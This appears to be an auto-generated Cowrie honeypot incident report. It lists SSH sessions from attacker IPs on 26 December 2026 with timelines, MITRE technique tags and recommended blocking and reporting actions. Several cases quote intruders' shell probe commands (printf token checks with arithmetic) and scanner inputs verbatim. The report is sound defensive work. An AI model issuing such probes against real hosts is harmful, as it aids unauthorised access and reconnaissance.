| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2579aae7c1918aac12151df2be8670ba_small_control'"'"' '"'"'check_2579aae7c1918aac12151df2be8670ba'"'"'', printf '\n%s|%s\n' 'check_2579aae7c1918aac12151df2be8670ba_small_control' 'check_2579aae7c1918aac12151df2be8670ba', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2579aae7c1918aac12151df2be8670ba_small_math'"'"' "$((621*148+88))"', (621*148+88, printf '\n%s|%s\n' 'check_2579aae7c1918aac12151df2be8670ba_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:47:14` | `cowrie.session.connect` |
| `2026-12-26 03:47:14` | `cowrie.client.version` |
| `2026-12-26 03:47:14` | `cowrie.client.kex` |
| `2026-12-26 03:47:20` | `cowrie.login.success` |
| `2026-12-26 03:47:22` | `cowrie.client.size` |
| `2026-12-26 03:47:23` | `cowrie.session.params` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| `2026-12-26 03:47:24` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bc2698888bea

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:49 |
| **Last Seen** | 2026-12-26 03:49 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ab104985ec14508534a074ec44b73569_small_control'"'"' '"'"'check_ab104985ec14508534a074ec44b73569'"'"'', printf '\n%s|%s\n' 'check_ab104985ec14508534a074ec44b73569_small_control' 'check_ab104985ec14508534a074ec44b73569', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ab104985ec14508534a074ec44b73569_small_math'"'"' "$((922*984+46))"', (922*984+46, printf '\n%s|%s\n' 'check_ab104985ec14508534a074ec44b73569_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:49:29` | `cowrie.session.connect` |
| `2026-12-26 03:49:30` | `cowrie.client.version` |
| `2026-12-26 03:49:30` | `cowrie.client.kex` |
| `2026-12-26 03:49:37` | `cowrie.login.success` |
| `2026-12-26 03:49:38` | `cowrie.client.size` |
| `2026-12-26 03:49:39` | `cowrie.session.params` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| `2026-12-26 03:49:39` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dd8fe2ee6cf8

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:51 |
| **Last Seen** | 2026-12-26 03:52 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_470486c1e55c1b3177cb632e580c4097_small_control'"'"' '"'"'check_470486c1e55c1b3177cb632e580c4097'"'"'', printf '\n%s|%s\n' 'check_470486c1e55c1b3177cb632e580c4097_small_control' 'check_470486c1e55c1b3177cb632e580c4097', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_470486c1e55c1b3177cb632e580c4097_small_math'"'"' "$((235*804+42))"', (235*804+42, printf '\n%s|%s\n' 'check_470486c1e55c1b3177cb632e580c4097_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:51:54` | `cowrie.session.connect` |
| `2026-12-26 03:51:55` | `cowrie.client.version` |
| `2026-12-26 03:51:55` | `cowrie.client.kex` |
| `2026-12-26 03:51:58` | `cowrie.login.success` |
| `2026-12-26 03:52:01` | `cowrie.client.size` |
| `2026-12-26 03:52:02` | `cowrie.session.params` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| `2026-12-26 03:52:03` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1b0f0a853be0

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:54 |
| **Last Seen** | 2026-12-26 03:54 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_65b63206bba5a6a690908eaf4c6a6d57_small_control'"'"' '"'"'check_65b63206bba5a6a690908eaf4c6a6d57'"'"'', printf '\n%s|%s\n' 'check_65b63206bba5a6a690908eaf4c6a6d57_small_control' 'check_65b63206bba5a6a690908eaf4c6a6d57', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_65b63206bba5a6a690908eaf4c6a6d57_small_math'"'"' "$((117*915+43))"', (117*915+43, printf '\n%s|%s\n' 'check_65b63206bba5a6a690908eaf4c6a6d57_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:54:15` | `cowrie.session.connect` |
| `2026-12-26 03:54:16` | `cowrie.client.version` |
| `2026-12-26 03:54:16` | `cowrie.client.kex` |
| `2026-12-26 03:54:19` | `cowrie.login.success` |
| `2026-12-26 03:54:21` | `cowrie.client.size` |
| `2026-12-26 03:54:22` | `cowrie.session.params` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| `2026-12-26 03:54:23` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7f55355bb1ac

| Field | Detail |
|---|---|
| **Source IP** | `35.206.155[.]103` |
| **First Seen** | 2026-12-26 03:56 |
| **Last Seen** | 2026-12-26 03:56 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:56:11` | `cowrie.session.connect` |
| `2026-12-26 03:56:11` | `cowrie.login.success` |
| `2026-12-26 03:56:11` | `cowrie.session.params` |
| `2026-12-26 03:56:11` | `cowrie.command.input` |
| `2026-12-26 03:56:11` | `cowrie.command.failed` |
| `2026-12-26 03:56:11` | `cowrie.command.input` |
| `2026-12-26 03:56:11` | `cowrie.command.failed` |
| `2026-12-26 03:56:11` | `cowrie.command.input` |
| `2026-12-26 03:56:11` | `cowrie.log.closed` |
| `2026-12-26 03:56:11` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.155[.]103` to AbuseIPDB if not already reported
- [ ] Block `35.206.155[.]103` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e29e96a69bfb

| Field | Detail |
|---|---|
| **Source IP** | `35.206.155[.]103` |
| **First Seen** | 2026-12-26 03:56 |
| **Last Seen** | 2026-12-26 03:56 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `HL:19` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:56:12` | `cowrie.session.connect` |
| `2026-12-26 03:56:12` | `cowrie.login.success` |
| `2026-12-26 03:56:12` | `cowrie.session.params` |
| `2026-12-26 03:56:12` | `cowrie.command.input` |
| `2026-12-26 03:56:12` | `cowrie.command.failed` |
| `2026-12-26 03:56:12` | `cowrie.command.input` |
| `2026-12-26 03:56:13` | `cowrie.log.closed` |
| `2026-12-26 03:56:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.155[.]103` to AbuseIPDB if not already reported
- [ ] Block `35.206.155[.]103` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-54582c0e1254

| Field | Detail |
|---|---|
| **Source IP** | `35.206.155[.]103` |
| **First Seen** | 2026-12-26 03:56 |
| **Last Seen** | 2026-12-26 03:56 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:56:13` | `cowrie.session.connect` |
| `2026-12-26 03:56:13` | `cowrie.login.success` |
| `2026-12-26 03:56:13` | `cowrie.session.params` |
| `2026-12-26 03:56:13` | `cowrie.command.input` |
| `2026-12-26 03:56:13` | `cowrie.command.failed` |
| `2026-12-26 03:56:13` | `cowrie.command.input` |
| `2026-12-26 03:56:13` | `cowrie.command.failed` |
| `2026-12-26 03:56:13` | `cowrie.command.input` |
| `2026-12-26 03:56:13` | `cowrie.log.closed` |
| `2026-12-26 03:56:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.155[.]103` to AbuseIPDB if not already reported
- [ ] Block `35.206.155[.]103` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7d3e29947022

| Field | Detail |
|---|---|
| **Source IP** | `35.206.155[.]103` |
| **First Seen** | 2026-12-26 03:56 |
| **Last Seen** | 2026-12-26 03:56 |
| **Session Duration** | 5s |
| **Login Attempts** | 2 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:56:13` | `cowrie.session.connect` |
| `2026-12-26 03:56:13` | `cowrie.login.success` |
| `2026-12-26 03:56:13` | `cowrie.login.success` |
| `2026-12-26 03:56:14` | `cowrie.session.params` |
| `2026-12-26 03:56:19` | `cowrie.log.closed` |
| `2026-12-26 03:56:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.155[.]103` to AbuseIPDB if not already reported
- [ ] Block `35.206.155[.]103` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-56222c2d6bbc

| Field | Detail |
|---|---|
| **Source IP** | `35.206.155[.]103` |
| **First Seen** | 2026-12-26 03:56 |
| **Last Seen** | 2026-12-26 03:56 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Content-Length: 399, Content-Type: text/xml; charset=utf-8, Soapaction: , Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:56:19` | `cowrie.session.connect` |
| `2026-12-26 03:56:19` | `cowrie.login.success` |
| `2026-12-26 03:56:19` | `cowrie.session.params` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| `2026-12-26 03:56:19` | `cowrie.command.failed` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| `2026-12-26 03:56:19` | `cowrie.command.failed` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| `2026-12-26 03:56:19` | `cowrie.command.failed` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| `2026-12-26 03:56:19` | `cowrie.command.failed` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| `2026-12-26 03:56:19` | `cowrie.command.failed` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| `2026-12-26 03:56:19` | `cowrie.command.input` |
| … | _12 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `35.206.155[.]103` to AbuseIPDB if not already reported
- [ ] Block `35.206.155[.]103` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-310a29fa65f9

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:56 |
| **Last Seen** | 2026-12-26 03:56 |
| **Session Duration** | 14s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_25ca3d93b3d78ae8472b4f3e0df791a0_small_control'"'"' '"'"'check_25ca3d93b3d78ae8472b4f3e0df791a0'"'"'', printf '\n%s|%s\n' 'check_25ca3d93b3d78ae8472b4f3e0df791a0_small_control' 'check_25ca3d93b3d78ae8472b4f3e0df791a0', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_25ca3d93b3d78ae8472b4f3e0df791a0_small_math'"'"' "$((702*899+72))"', (702*899+72, printf '\n%s|%s\n' 'check_25ca3d93b3d78ae8472b4f3e0df791a0_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:56:32` | `cowrie.session.connect` |
| `2026-12-26 03:56:32` | `cowrie.client.version` |
| `2026-12-26 03:56:32` | `cowrie.client.kex` |
| `2026-12-26 03:56:36` | `cowrie.login.success` |
| `2026-12-26 03:56:39` | `cowrie.client.size` |
| `2026-12-26 03:56:40` | `cowrie.session.params` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| `2026-12-26 03:56:41` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (306) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-9bead16d1273 | HIGH | `2.57.122[.]209` | 2026-12-26 03:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a8f58db1b870 | HIGH | `2.57.122[.]209` | 2026-12-26 04:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-622a296f7f79 | HIGH | `2.57.122[.]209` | 2026-12-26 04:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f7b797b5ce36 | HIGH | `2.57.122[.]209` | 2026-12-26 04:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5329e9163fc0 | HIGH | `2.57.122[.]209` | 2026-12-26 04:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1bce941e2cc3 | HIGH | `35.210.58[.]125` | 2026-12-26 04:08 | Y | 2 | 0 | `T1078` |
| IR-220a2eeb7dba | HIGH | `95.111.234[.]80` | 2026-12-26 04:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d044daf4aab2 | HIGH | `2.57.122[.]209` | 2026-12-26 04:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4b1f12d5d8d2 | HIGH | `2.57.122[.]209` | 2026-12-26 04:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a8c038bdb9a1 | HIGH | `129.121.98[.]14` | 2026-12-26 04:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2aed09ef8caa | HIGH | `2.57.122[.]209` | 2026-12-26 04:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2dff62730bf2 | HIGH | `134.209.193[.]165` | 2026-12-26 04:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0e228e78f42c | HIGH | `101.37.101[.]6` | 2026-12-26 04:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-94ae83501ddb | HIGH | `2.57.122[.]209` | 2026-12-26 04:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-424dd12bd2af | HIGH | `2.57.122[.]209` | 2026-12-26 04:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9bf79210daee | HIGH | `104.236.144[.]123` | 2026-12-26 04:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-351e7542b39f | HIGH | `2.57.122[.]209` | 2026-12-26 04:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-607d128e6426 | HIGH | `43.129.56[.]70` | 2026-12-26 04:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a64c7f67bfe2 | HIGH | `65.254.95[.]190` | 2026-12-26 04:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1a7e7d28fc88 | HIGH | `2.57.122[.]209` | 2026-12-26 04:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-40f189a1b174 | HIGH | `77.90.185[.]29` | 2026-12-26 04:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c35943d6ba1d | HIGH | `2.57.122[.]209` | 2026-12-26 04:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b25583725689 | HIGH | `115.178.75[.]243` | 2026-12-26 04:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f94f53d5f07f | HIGH | `2.57.122[.]209` | 2026-12-26 04:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-533f792b4191 | HIGH | `157.230.242[.]116` | 2026-12-26 04:30 | Y | 0 | 0 | `T1078 · T1592` |
| IR-002bddc1a485 | HIGH | `35.206.135[.]14` | 2026-12-26 04:33 | Y | 2 | 0 | `T1078` |
| IR-b57ef08fb8f6 | HIGH | `58.34.100[.]58` | 2026-12-26 04:35 | Y | 1 | 0 | `T1078 · T1592` |
| IR-29a4d7227eb6 | HIGH | `138.226.239[.]233` | 2026-12-26 04:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-504208c00b69 | HIGH | `177.70.164[.]30` | 2026-12-26 04:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3d1b40d19984 | HIGH | `47.79.126[.]65` | 2026-12-26 04:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1b1522093d88 | HIGH | `196.219.224[.]230` | 2026-12-26 04:40 | Y | 17 | 1 | `T1021.004 · T1078 · T1083` |
| IR-11623647d40c | HIGH | `83.234.160[.]50` | 2026-12-26 04:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cc2c7f10fab9 | HIGH | `36.104.144[.]114` | 2026-12-26 04:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4de7132c508b | HIGH | `43.167.20[.]102` | 2026-12-26 04:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e9c5dbf68279 | HIGH | `103.63.101[.]24` | 2026-12-26 04:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3e311694618e | HIGH | `212.145.201[.]228` | 2026-12-26 04:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-df6288f371e1 | HIGH | `64.227.49[.]223` | 2026-12-26 04:59 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0e2ee16c1fe9 | HIGH | `47.99.135[.]232` | 2026-12-26 05:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fc8b5d70de39 | HIGH | `139.59.90[.]37` | 2026-12-26 05:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5cea0e1d8c4c | HIGH | `35.206.140[.]186` | 2026-12-26 05:05 | Y | 0 | 0 | `T1078 · T1592` |
| IR-be1ebb37a03e | HIGH | `80.94.92[.]179` | 2026-12-26 05:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6ee5e1750236 | HIGH | `47.237.156[.]219` | 2026-12-26 05:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5e6ee2f4b5e6 | HIGH | `43.160.227[.]29` | 2026-12-26 05:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4ce98fad6461 | HIGH | `80.94.92[.]179` | 2026-12-26 05:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-024195f6b926 | HIGH | `80.94.92[.]179` | 2026-12-26 05:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b8464c77d0c3 | HIGH | `80.94.92[.]179` | 2026-12-26 05:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0b8a549cd319 | HIGH | `83.52.8[.]192` | 2026-12-26 05:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9f2a54cafcee | HIGH | `95.65.98[.]52` | 2026-12-26 05:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-22e6a07ee7b8 | HIGH | `164.52.105[.]37` | 2026-12-26 05:30 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ec3d926f2b97 | HIGH | `47.236.101[.]68` | 2026-12-26 05:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-71c27199d9d1 | HIGH | `47.236.24[.]182` | 2026-12-26 05:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b197ed91fba7 | HIGH | `47.237.113[.]245` | 2026-12-26 05:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0ec57c4d4bb9 | HIGH | `47.84.108[.]88` | 2026-12-26 05:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b960e8de33f7 | HIGH | `89.218.69[.]66` | 2026-12-26 05:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a8bccc0783e3 | HIGH | `27.112.78[.]170` | 2026-12-26 05:42 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8979f278d1ab | HIGH | `165.154.22[.]180` | 2026-12-26 05:43 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-b1b9817c95e3 | HIGH | `165.154.22[.]180` | 2026-12-26 05:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-78b13f7a2824 | HIGH | `8.219.12[.]202` | 2026-12-26 05:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e7cec01ec6ca | HIGH | `47.76.251[.]254` | 2026-12-26 05:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-746d96157e44 | HIGH | `103.230.159[.]190` | 2026-12-26 05:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-67117f2ae3a2 | HIGH | `47.245.97[.]128` | 2026-12-26 05:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d8b91609b184 | HIGH | `174.138.54[.]13` | 2026-12-26 05:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-57403172e3b2 | HIGH | `8.219.161[.]97` | 2026-12-26 05:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b6141948e475 | HIGH | `8.222.235[.]129` | 2026-12-26 05:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5e304610195b | HIGH | `35.130.192[.]180` | 2026-12-26 05:54 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2f42da7f411d | HIGH | `8.222.154[.]180` | 2026-12-26 06:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c50ee0412581 | HIGH | `47.250.215[.]156` | 2026-12-26 06:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e0b3de0ae382 | HIGH | `47.83.26[.]240` | 2026-12-26 06:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4123ff27adff | HIGH | `38.22.170[.]10` | 2026-12-26 06:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-01a5fdbd8df5 | HIGH | `47.236.143[.]61` | 2026-12-26 06:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e021304e8759 | HIGH | `43.153.35[.]126` | 2026-12-26 06:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2788d02fb659 | HIGH | `47.109.129[.]19` | 2026-12-26 06:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1cccc95f1d12 | HIGH | `47.236.131[.]170` | 2026-12-26 06:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1ef94bb4c7d9 | HIGH | `47.237.76[.]121` | 2026-12-26 06:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ed18362bdff7 | HIGH | `77.90.185[.]29` | 2026-12-26 06:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-436c3da6ec01 | HIGH | `47.237.6[.]85` | 2026-12-26 07:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-419f6dd86749 | HIGH | `186.96.158[.]180` | 2026-12-26 07:07 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-45cb5c8320ea | HIGH | `186.96.158[.]180` | 2026-12-26 07:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b110a5d9907e | HIGH | `47.254.56[.]138` | 2026-12-26 07:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4f4904e6f0db | HIGH | `8.137.50[.]4` | 2026-12-26 07:10 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-980e03ce4c4f | HIGH | `8.137.50[.]4` | 2026-12-26 07:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-70bae27d4c46 | HIGH | `92.118.39[.]50` | 2026-12-26 07:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0e261efd90fd | HIGH | `92.118.39[.]50` | 2026-12-26 07:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-363e1c1936ee | HIGH | `175.178.1[.]227` | 2026-12-26 07:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5e853d81e29f | HIGH | `212.47.64[.]158` | 2026-12-26 07:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5152cb8acb39 | HIGH | `92.118.39[.]50` | 2026-12-26 07:26 | Y | 27 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6672d6dd68fa | HIGH | `47.84.46[.]181` | 2026-12-26 07:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-df995dede4a9 | HIGH | `165.154.22[.]180` | 2026-12-26 07:33 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-1e0ddc8d2efa | HIGH | `165.154.22[.]180` | 2026-12-26 07:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0692df716500 | HIGH | `125.134.167[.]124` | 2026-12-26 07:35 | Y | 9 | 0 | `T1057 · T1078 · T1083` |
| IR-bfc8a1799f45 | HIGH | `193.47.62[.]153` | 2026-12-26 07:41 | Y | 1 | 0 | `T1078 · T1592` |
| IR-5cec34afefe0 | HIGH | `206.42.49[.]116` | 2026-12-26 07:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-79f7c7e8d6fc | HIGH | `47.84.46[.]8` | 2026-12-26 07:57 | Y | 0 | 0 | `T1078 · T1592` |
